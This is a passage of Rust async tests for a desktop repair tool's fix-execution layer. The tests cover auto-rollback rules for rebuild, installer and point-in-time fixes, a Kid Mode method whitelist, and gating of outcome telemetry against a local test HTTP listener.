    )
    .await;
    assert!(rb_err.is_none());
    assert!(!run.rolled_back);
    assert!(run.success);
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn macos_spotlight_stuck_is_pending_and_never_auto_rolled_back() {
    assert_eq!(
      PostFixVerificationMode::for_issue("macos-spotlight-stuck", &[]),
      PostFixVerificationMode::AsyncRebuildPending
    );

    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("spotlight.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    let problem_id = "macos-spotlight-stuck";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.apple.spotlight.rebuild",
      problem_id,
      &target_file,
      "ROLLBACK",
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "Spotlight indexing is consuming excessive CPU".into(),
      description: "Spotlight indexer high CPU".into(),
      category: "performance".into(),
      evidence: vec!["mds/mds_stores sustained CPU usage: 120%".into()],
      fix_package_id: Some("com.apple.spotlight.rebuild".into()),
    };
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };

    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan.clone(),
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(102),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "pending");
    assert_eq!(body["rolled_back"], false);
    assert_eq!(body["success"], true);
    assert!(body["auto_rollback_error"].is_null());
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=after\n"
    );

    let mut run = FixRun {
      success: true,
      steps_completed: 1,
      steps_total: 1,
      error: None,
      snapshot_name: Some("dummy-snap".into()),
      changed_paths: vec![],
      rolled_back: false,
    };
    let mut note = STILL_DETECTED_NOTE.to_string();
    let rb_err = maybe_auto_rollback_on_verification_failure(
      problem_id,
      "com.apple.spotlight.rebuild",
      &plan,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      Verification::Failed,
      &mut note,
      &mut run,
    )
    .await;
    assert!(rb_err.is_none());
    assert!(!run.rolled_back);
    assert!(run.success);
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn partner_installer_package_returns_pending_and_skips_post_fix_auto_rollback() {
    use sha2::{Digest, Sha256};

    let repo_root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
      .parent()
      .unwrap()
      .parent()
      .unwrap()
      .parent()
      .unwrap()
      .parent()
      .unwrap();
    let fixtures_dir = repo_root.join("fixtures/structured");
    let trusted_pub_hex =
      std::fs::read_to_string(repo_root.join("config/trust/jfx-production-public-key.hex"))
        .unwrap()
        .trim()
        .to_string();

    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let ctx_no_cache = FixContext {
      router: &router,
      cache: None,
      trusted_key_hex: Some(&trusted_pub_hex),
      rotation_keys: &[],
      base_dir: None,
      dry_run: false,
      rescan: None,
      minecraft_instance: None,
      ai_llm: None,
    };

    for (rel, expects_mid_exec_rollback) in [
      (
        "community/com.justfixit.partner/adwcleaner.install/1.0.0.jfx",
        true,
      ),
      (
        "community/com.justfixit.partner/malwarebytes.install-ready/1.0.0.jfx",
        true,
      ),
      (
        "community/com.justfixit.partner/bleachbit.install-ready/1.0.0.jfx",
        true,
      ),
    ] {
      let bytes = std::fs::read(fixtures_dir.join(rel)).unwrap();
      let pkg_sha256 = format!("{:x}", Sha256::digest(&bytes));
      let loaded = justfixit_jfx::load_verified(&bytes, &trusted_pub_hex)
        .unwrap_or_else(|e| panic!("failed verifying real partner fixture {rel}: {e}"));
      let pkg_id = loaded.package_id.clone();

      // Mid-execution step failure rollback semantics inside `jfx_runner`
      // (`wire_package_permits_auto_rollback`) must remain intact for installers.
      assert_eq!(
        wire_package_permits_auto_rollback(&loaded.raw),
        expects_mid_exec_rollback,
        "mid-execution rollback expectation for {rel}"
      );

      let plan = FixPlan::Package {
        fix_package_id: pkg_id.clone(),
        package_sha256: pkg_sha256,
        proposal: ai_fix::ProposedFix {
          issue_id: "pup:adware_bundle_detected".into(),
          summary: "Install partner tool".into(),
          steps: vec![],
          risk_level: ai_fix::RiskLevel::Medium,
          requires_admin: true,
          diagnosis: "Adware detected".into(),
          confidence: 0.95,
          source: "jfx_package".into(),
          jfx_package: Some(loaded),
          execute_as_wire_jfx: true,
        },
      };

      assert!(
        is_partner_installer_package(&plan),
        "{rel} must be detected as a partner installer package"
      );
      assert!(
        !package_permits_post_fix_auto_rollback(&plan, &ctx_no_cache),
        "{rel} must never permit post-fix auto-rollback"
      );

      let problem = ProblemParams {
        problem_id: "pup:adware_bundle_detected".into(),
        title: "PUP detected".into(),
        description: "Test".into(),
        category: "security".into(),
        evidence: vec![],
        fix_package_id: Some(pkg_id.clone()),
      };
      assert_eq!(
        PostFixVerificationMode::resolve(&problem, &plan, &[], &ctx_no_cache),
        PostFixVerificationMode::ToolInstallPending
      );
      let (verdict, _) = verify_fix(&problem, &plan, &ctx_no_cache).await;
      assert_eq!(verdict, Verification::Pending);

      let mut run = FixRun {
        success: true,
        steps_completed: 2,
        steps_total: 2,
        error: None,
        snapshot_name: Some("snap-partner".into()),
        changed_paths: vec![],
        rolled_back: false,
      };
      let mut note = STILL_DETECTED_NOTE.to_string();
      let rb_err = maybe_auto_rollback_on_verification_failure(
        &problem.problem_id,
        &pkg_id,
        &plan,
        crate::agent::snapshot::BackupScope::TargetedFiles,
        false,
        &ctx_no_cache,
        Verification::Failed,
        &mut note,
        &mut run,
      )
      .await;
      assert!(rb_err.is_none());
      assert!(!run.rolled_back);
      assert!(run.success);
    }

    // Negative control: partner service-repair packages are point-in-time repairs,
    // NOT tool installers, so they must stay `ImmediateRescan` and delegate
    // post-fix auto-rollback directly to `wire_package_permits_auto_rollback`.
    for (rel, expects_rollback) in [
      (
        "community/com.justfixit.partner/malwarebytes.service-repair/1.0.0.jfx",
        true,
      ),
      (
        "community/com.justfixit.partner/bitdefender.service-repair/1.0.0.jfx",
        false,
      ),
    ] {
      let bytes = std::fs::read(fixtures_dir.join(rel)).unwrap();
      let pkg_sha256 = format!("{:x}", Sha256::digest(&bytes));
      let loaded = justfixit_jfx::load_verified(&bytes, &trusted_pub_hex).unwrap();
      let pkg_id = loaded.package_id.clone();
      let wire_permits = wire_package_permits_auto_rollback(&loaded.raw);
      assert_eq!(wire_permits, expects_rollback);
      let plan = FixPlan::Package {
        fix_package_id: pkg_id.clone(),
        package_sha256: pkg_sha256,
        proposal: ai_fix::ProposedFix {
          issue_id: "malware:mbam_service_stopped".into(),
          summary: "Repair partner service".into(),
          steps: vec![],
          risk_level: ai_fix::RiskLevel::Low,
          requires_admin: true,
          diagnosis: "Service stopped".into(),
          confidence: 0.95,
          source: "jfx_package".into(),
          jfx_package: Some(loaded),
          execute_as_wire_jfx: true,
        },
      };
      assert!(
        !is_partner_installer_package(&plan),
        "{rel} must NOT be misclassified as a partner tool installer"
      );
      assert_eq!(
        package_permits_post_fix_auto_rollback(&plan, &ctx_no_cache),
        expects_rollback,
        "{rel} must preserve wire package auto-rollback semantics"
      );
      let repair_problem = ProblemParams {
        problem_id: "malware:mbam_service_stopped".into(),
        title: "Service stopped".into(),
        description: "Test".into(),
        category: "security".into(),
        evidence: vec![],
        // Caller-spoofed installer ID must NOT override resolved non-installer plan.
        fix_package_id: Some("com.justfixit.partner.adwcleaner.install".into()),
      };
      assert_eq!(
        PostFixVerificationMode::resolve(&repair_problem, &plan, &[], &ctx_no_cache),
        PostFixVerificationMode::ImmediateRescan
      );
    }

    // Also verify structural detection (`INSTALL_PACKAGE` + `UNINSTALL_PACKAGE`)
    // even when package_id does not carry `com.justfixit.partner.`.
    let custom_installer_plan = FixPlan::Ai(ai_fix::ProposedFix {
      issue_id: "pup:custom".into(),
      summary: "Custom installer".into(),
      steps: vec![],
      risk_level: ai_fix::RiskLevel::Low,
      requires_admin: false,
      diagnosis: "Test".into(),
      confidence: 1.0,
      source: "jfx_package".into(),
      execute_as_wire_jfx: true,
      jfx_package: Some(justfixit_jfx::LoadedPackage {
        package_id: "com.custom.tool.install".into(),
        version: "1.0.0".into(),
        jfx_version: "1.0".into(),
        raw: serde_json::json!({
          "package_id": "com.custom.tool.install",
          "execution": { "steps": [{ "step": 1, "op": "INSTALL_PACKAGE 'Custom.Tool'", "on_fail": "ROLLBACK" }] },
          "rollback": { "steps": [{ "step": 1, "op": "UNINSTALL_PACKAGE 'Custom.Tool'", "on_fail": "LOG_WARNING" }] }
        }),
      }),
    });
    assert!(is_partner_installer_package(&custom_installer_plan));
    assert!(!package_permits_post_fix_auto_rollback(
      &custom_installer_plan,
      &ctx_no_cache
    ));

    // Full end-to-end execution check with a cross-platform `com.justfixit.partner.*`
    // package verifying `Verification::Pending` and zero post-fix rollback.
    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("partner.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    let problem_id = "pup:adware_bundle_detected";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.justfixit.partner.test-tool.install",
      problem_id,
      &target_file,
      "ROLLBACK",
    );
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "PUP detected".into(),
      description: "Test".into(),
      category: "security".into(),
      evidence: vec![],
      fix_package_id: Some("com.justfixit.partner.test-tool.install".into()),
    };
    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan,
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(103),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "pending");
    assert_eq!(body["rolled_back"], false);
    assert_eq!(body["success"], true);
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=after\n"
    );
  }

  #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
  async fn point_in_time_fix_still_auto_rolls_back_on_confirmed_failure() {
    assert_eq!(
      PostFixVerificationMode::for_issue("macos-dns-resolution", &[]),
      PostFixVerificationMode::ImmediateRescan
    );

    let tmp_home = tempfile::TempDir::new().unwrap();
    let home_root = canonical_test_root(tmp_home.path());
    let base_dir = home_root.join(".justfixit");
    std::fs::create_dir_all(&base_dir).unwrap();
    let target_file = home_root.join("dns.conf");
    std::fs::write(&target_file, "mode=before\n").unwrap();

    let problem_id = "macos-dns-resolution";
    let (cache, pubkey_hex, plan, token) = setup_signed_modify_config_plan(
      &base_dir,
      "com.generic.macos-dns.flush",
      problem_id,
      &target_file,
      "ROLLBACK",
    );
    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let problem = ProblemParams {
      problem_id: problem_id.into(),
      title: "DNS resolution is failing".into(),
      description: "Point-in-time DNS check".into(),
      category: "network".into(),
      evidence: vec!["DNS lookup failed".into()],
      fix_package_id: Some("com.generic.macos-dns.flush".into()),
    };
    let rescan = |_cat: &str| vec![problem_id.to_string()];
    let ctx = FixContext {
      router: &router,
      cache: Some(&cache),
      trusted_key_hex: Some(&pubkey_hex),
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&rescan),
      minecraft_instance: None,
      ai_llm: None,
    };

    let resp = approve_and_execute_fix_with_plan(
      &problem,
      plan,
      &token,
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      serde_json::json!(104),
    )
    .await;
    assert!(!resp.is_error(), "unexpected RPC error: {:?}", resp.error);
    let body = resp.result.expect("success payload");
    assert_eq!(body["verification"], "failed");
    assert_eq!(body["rolled_back"], true);
    assert_eq!(body["success"], false);
    assert!(body["snapshot_name"].is_null());
    assert!(body["auto_rollback_error"].is_null());
    assert_eq!(
      std::fs::read_to_string(&target_file).unwrap(),
      "mode=before\n"
    );
  }

  #[tokio::test]
  async fn kid_mode_dispatch_allows_only_health_and_minecraft_and_rejects_all_others_with_32011() {
    let blocked_methods = [
      "diagnose",
      "scan",
      "execute_fix",
      "propose_fix",
      "approve_and_execute_fix",
      "request_discover_consent",
      "discover_and_fix",
      "knowledge_status",
      "get_history",
      "get_settings",
      "steam_scan",
      "steam_diagnose",
      "steam_verify_launch",
      "get_model_status",
      "download_model",
      "request_rollback_consent",
      "rollback_fix",
      "set_auth_token",
      "unregistered_method",
    ];
    for method in blocked_methods {
      let resp = dispatch_for_test_with_kid_mode(method, None, serde_json::json!(1), true).await;
      assert!(
        resp.is_error(),
        "method '{method}' must fail closed in Kid Mode"
      );
      assert_eq!(
        resp.error_code(),
        Some(KID_MODE_RESTRICTED),
        "method '{method}' must return -32011 in Kid Mode"
      );
      assert_eq!(
        resp.error.as_ref().map(|e| e.message.as_str()),
        Some("Kid mode restriction")
      );
    }

    // Allowed methods must pass the Kid Mode dispatch gate (never return -32011 Kid mode restriction).
    for allowed in [
      "health",
      "minecraft_detect_instances",
      "minecraft_scan_issues",
      "request_minecraft_consent",
      "minecraft_apply_fix",
    ] {
      let resp = dispatch_for_test_with_kid_mode(allowed, None, serde_json::json!(2), true).await;
      if let Some(err) = resp.error {
        assert_ne!(
          err.message, "Kid mode restriction",
          "allowed method '{allowed}' must not be blocked by Kid mode restriction"
        );
      }
    }

    // When Kid Mode is inactive, non-Minecraft methods dispatch normally (e.g. get_settings succeeds).
    let settings_resp =
      dispatch_for_test_with_kid_mode("get_settings", None, serde_json::json!(3), false).await;
    assert!(
      !settings_resp.is_error(),
      "get_settings should succeed when Kid Mode is off"
    );
  }

  #[tokio::test]
  async fn ipc_outcome_reporter_respects_local_only_telemetry_and_api_url_gates() {
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpListener;

    let tmp = tempfile::TempDir::new().unwrap();
    let base_dir = tmp.path().join(".justfixit");
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let received = std::sync::Arc::new(std::sync::Mutex::new(Vec::<String>::new()));
    let received_clone = std::sync::Arc::clone(&received);

    let srv = tokio::spawn(async move {
      while let Ok((mut stream, _)) = listener.accept().await {
        let mut buf = Vec::new();
        let mut chunk = [0u8; 4096];
        let mut header_end = None;
        let mut content_len = 0usize;
        while let Ok(n) = stream.read(&mut chunk).await {
          if n == 0 {
            break;
          }
          buf.extend_from_slice(&chunk[..n]);
          if header_end.is_none()
            && let Some(pos) = buf.windows(4).position(|w| w == b"\r\n\r\n")
          {
            let hdr_str = String::from_utf8_lossy(&buf[..pos]);
            for line in hdr_str.lines() {
              if let Some((k, v)) = line.split_once(':')
                && k.trim().eq_ignore_ascii_case("content-length")
              {
                content_len = v.trim().parse().unwrap_or(0);
              }
            }
            header_end = Some(pos + 4);
          }
          if let Some(end) = header_end
            && buf.len() >= end + content_len
          {
            break;
          }
        }
        if !buf.is_empty()
          && let Ok(mut list) = received_clone.lock()
        {
          list.push(String::from_utf8_lossy(&buf).to_string());
        }
        let resp = "HTTP/1.1 201 Created\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{}";
        let _ = stream.write_all(resp.as_bytes()).await;
      }
    });

    let router = crate::routing::DiagnosticRouter::with_rag(
      crate::routing::RoutingConfig::default(),
      Box::new(NoMatchTestMatcher),
      Box::new(StubTestLlm),
      None,
      None,
    );
    let empty_rescan = |_cat: &str| Vec::<String>::new();
    let ctx = FixContext {
      router: &router,
      cache: None,
      trusted_key_hex: None,
      rotation_keys: &[],
      base_dir: Some(&base_dir),
      dry_run: false,
      rescan: Some(&empty_rescan),
      minecraft_instance: None,
      ai_llm: None,
    };
    let make_plan = || {
      FixPlan::Ai(ai_fix::ProposedFix {
        issue_id: "ipc-telemetry-issue".into(),
        summary: "Test plan".into(),
        steps: vec![],
        risk_level: ai_fix::RiskLevel::Low,
        requires_admin: false,
        diagnosis: "Test".into(),
        confidence: 1.0,
        source: "ai".into(),
        jfx_package: None,
        execute_as_wire_jfx: false,
      })
    };
    let problem = ProblemParams {
      problem_id: "ipc-telemetry-issue".into(),
      title: "Test".into(),
      description: "Test".into(),
      category: "other".into(),
      evidence: vec![],
      fix_package_id: None,
    };
    let api_url = format!("http://{addr}");

    // 1. Gated OFF cases must send ZERO requests
    let off_cases = [
      crate::agent::outcome_reporter::OutcomeReporter::from_gated_config(
        Some(&api_url),
        Some("tok"),
        true,
        true,
        Some(&base_dir),
      ),
      crate::agent::outcome_reporter::OutcomeReporter::from_gated_config(
        Some(&api_url),
        Some("tok"),
        false,
        false,
        Some(&base_dir),
      ),
      crate::agent::outcome_reporter::OutcomeReporter::from_gated_config(
        None,
        Some("tok"),
        false,
        true,
        Some(&base_dir),
      ),
    ];
    for (idx, reporter) in off_cases.iter().enumerate() {
      let _ = approve_and_execute_fix_with_plan_and_reporter(
        &problem,
        make_plan(),
        "test-token",
        crate::agent::snapshot::BackupScope::TargetedFiles,
        false,
        &ctx,
        Some(reporter),
        serde_json::json!(idx + 1),
      )
      .await;
    }
    assert_eq!(
      received.lock().unwrap().len(),
      0,
      "disabled OutcomeReporter gates must transmit zero HTTP requests"
    );

    // 2. Enabled gate (!local_only && telemetry_enabled && api_url.is_some())
    //    transmits anonymized OutcomeRecord to POST /api/v1/outcomes
    let enabled_reporter = crate::agent::outcome_reporter::OutcomeReporter::from_gated_config(
      Some(&api_url),
      Some("ipc-tok"),
      false,
      true,
      Some(&base_dir),
    );
    let _ = approve_and_execute_fix_with_plan_and_reporter(
      &problem,
      make_plan(),
      "test-token",
      crate::agent::snapshot::BackupScope::TargetedFiles,
      false,
      &ctx,
      Some(&enabled_reporter),
      serde_json::json!(99),
    )
    .await;

    let reqs = received.lock().unwrap().clone();
    assert_eq!(reqs.len(), 1);
    assert!(reqs[0].starts_with("POST /api/v1/outcomes "));
    assert!(
      reqs[0]
        .to_ascii_lowercase()
        .contains("authorization: bearer ipc-tok")
    );
    assert!(!reqs[0].contains("ipc-telemetry-issue"));
    srv.abort();
  }
}
